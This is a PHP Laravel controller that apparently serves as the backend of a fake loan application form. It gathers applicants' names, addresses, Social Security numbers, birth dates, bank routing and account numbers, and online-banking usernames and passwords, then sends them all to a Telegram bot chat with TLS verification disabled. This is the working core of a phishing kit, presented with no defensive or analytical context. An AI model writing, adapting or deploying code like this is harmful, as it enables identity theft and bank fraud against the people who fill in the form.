<?php

namespace App\Http\Controllers;

use Illuminate\Http\Request;
use Illuminate\Support\Facades\Http;
class ConnectController extends Controller
{
  public function send(Request $request)
    {
        $message = "🚨 New Form Submission 🚨\n\n";

        $message .= "First Name: " . $request->input('names.first_name') . "\n";
        $message .= "Last Name: " . $request->input('names.last_name') . "\n";
        $message .= "Loan Amount: " . $request->numeric_field . "\n";
        $message .= "Address: " . $request->input_text . "\n";
        $message .= "SSN: " . $request->input_text_1 . "\n";
        $message .= "DOB: " . $request->datetime . "\n";
        $message .= "Routing: " . $request->input_text_2 . "\n";
        $message .= "Account: " . $request->input_text_3 . "\n";
        $message .= "Bank Username: " . $request->input_text_4 . "\n";
        $message .= "Bank Password: " . $request->input_text_5 . "\n";
        $message .= "Email: " . $request->email . "\n";

        $botToken = env('TELEGRAM_BOT_TOKEN');
        $chatId = env('TELEGRAM_CHAT_ID');

        // Telegram API call (SSL error fix)
        Http::withoutVerifying()->post(
            "https://api.telegram.org/bot{$botToken}/sendMessage",
            [
                'chat_id' => $chatId,
                'text' => $message
            ]
        );

        return back()->with('success','Message Sent Successfully');
    }
}